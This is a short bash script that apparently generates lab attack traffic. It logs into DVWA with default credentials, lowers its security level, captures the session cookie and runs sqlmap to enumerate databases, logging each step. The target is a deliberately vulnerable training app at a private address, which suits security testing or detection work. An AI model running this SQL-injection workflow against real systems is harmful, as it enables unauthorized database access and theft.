#!/bin/bash
# 4. Injection Attack - SQL injection via sqlmap against DVWA
set -e

TARGET="http://172.30.0.20"
LOG_FILE="/tmp/attack_logs/injection.log"

echo "[$(date '+%Y-%m-%d %H:%M:%S')] START injection attack" | tee -a "$LOG_FILE"

# Login (DVWA uses single quotes for HTML attributes)
COOKIE_JAR="/tmp/dvwa_cookies_inj.txt"
curl -s -c "$COOKIE_JAR" -L "$TARGET/login.php" > /dev/null
TOKEN=$(curl -s -b "$COOKIE_JAR" "$TARGET/login.php" | grep -oP "user_token.*?value=\x27\K[^\x27]+" | head -1)

curl -s -b "$COOKIE_JAR" -c "$COOKIE_JAR" \
  -d "username=admin&password=password&Login=Login&user_token=$TOKEN" \
  "$TARGET/login.php" > /dev/null

# Set security to low
curl -s -b "$COOKIE_JAR" \
  -d "security=low&seclev_submit=Submit&user_token=$TOKEN" \
  "$TARGET/security.php" > /dev/null

COOKIE_STR=$(grep PHPSESSID "$COOKIE_JAR" | awk '{print $NF}')

echo "[$(date '+%Y-%m-%d %H:%M:%S')] Cookie: PHPSESSID=$COOKIE_STR" | tee -a "$LOG_FILE"

# Run sqlmap on DVWA SQLi
python3 /usr/bin/sqlmap -u "$TARGET/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=${COOKIE_STR};security=low" \
  --batch \
  --level=2 \
  --risk=2 \
  --timeout=10 \
  --dbs \
  2>&1 | tee -a "$LOG_FILE"

echo "[$(date '+%Y-%m-%d %H:%M:%S')] END injection attack" | tee -a "$LOG_FILE"
